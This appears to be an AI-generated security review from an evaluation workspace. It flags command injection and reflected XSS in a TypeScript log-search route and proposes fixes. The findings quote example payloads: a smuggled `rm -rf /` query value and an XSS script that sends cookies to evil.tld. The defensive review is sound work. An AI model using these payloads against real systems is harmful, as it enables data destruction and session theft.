# Security Review

**Scope:** `f:/Projects/AI/ClaudeCore/.claude/skills/security-reviewer-workspace/iteration-1/xss-and-command-injection/input.txt` (source identifies itself as `search/logs.ts`)

## Findings

🔴 Rule: injection-prevention/command-injection
File: search/logs.ts:5
Issue: `req.query.term` is interpolated directly into a shell string passed to `exec()`. A value like `x" ; rm -rf / #` (or `` `$(...)` ``/`&&`/`|` payloads) breaks out of the quoted argument and executes arbitrary shell commands with the server process's privileges. Trace: `req.query.term` (untrusted, attacker-controlled query string) → template literal → `exec()`, with no sanitization or escaping in between.
Fix: Replace `exec` with `execFile('grep', ['-r', req.query.term, '/var/logs'], cb)` so the argument is passed out-of-shell and cannot be reinterpreted. Additionally validate `req.query.term` (type, length, character allowlist) before use — see the input-validation finding folded into this one.

🔴 Rule: input-validation-and-output-encoding/xss
File: search/logs.ts:6
Issue: `req.query.term` and `stdout` (which itself embeds the unescaped, attacker-controlled term echoed back by `grep`) are written into the HTML response via template literal with no HTML-escaping. A request like `?term=<script>fetch('//evil.tld/c?'+document.cookie)</script>` is reflected verbatim into `<div>`, giving a classic reflected XSS.
Fix: HTML-escape both `req.query.term` and `stdout` before interpolation (e.g., a templating engine with auto-escaping such as EJS/Pug in escaped mode, or an explicit escape helper), and set a restrictive `Content-Security-Policy` response header as defense-in-depth.

🟡 Rule: data-protection/missing-security-headers
File: search/logs.ts:4
Issue: The handler sends an HTML response with no security headers configured anywhere in this route (no CSP, X-Content-Type-Options, X-Frame-Options, HSTS). This removes a defense-in-depth layer that would reduce the impact of the XSS finding above and of any future markup-injection regression.
Fix: Apply a security-headers middleware (e.g., `helmet`) globally so all responses, including this one, carry CSP/X-Content-Type-Options/X-Frame-Options/HSTS by default.

## Recommendations

1. The root cause for both 🔴 findings is the same: `req.query.term` is used unvalidated at two different sinks (a shell command and an HTML response). Add a single input-validation step immediately after reading `req.query.term` (type/length/character-class check, reject or reduce to an allowlisted charset) so both sinks receive an already-safe value in addition to the sink-specific fixes (execFile, HTML-escaping) above.
2. `stdout` returned from `grep -r` over `/var/logs` is sent straight to the client; confirm that exposing raw log file contents to whoever can hit `/search` is an intended product behavior and not itself an information-disclosure concern — this is outside the graded checklist (no dedicated rule covers "search results may leak sensitive log content") but worth a product/security-owner decision.

## Verdict: ❌ FAIL

Two 🔴 blockers (command injection, reflected XSS) and one 🟡 warning (missing security headers).
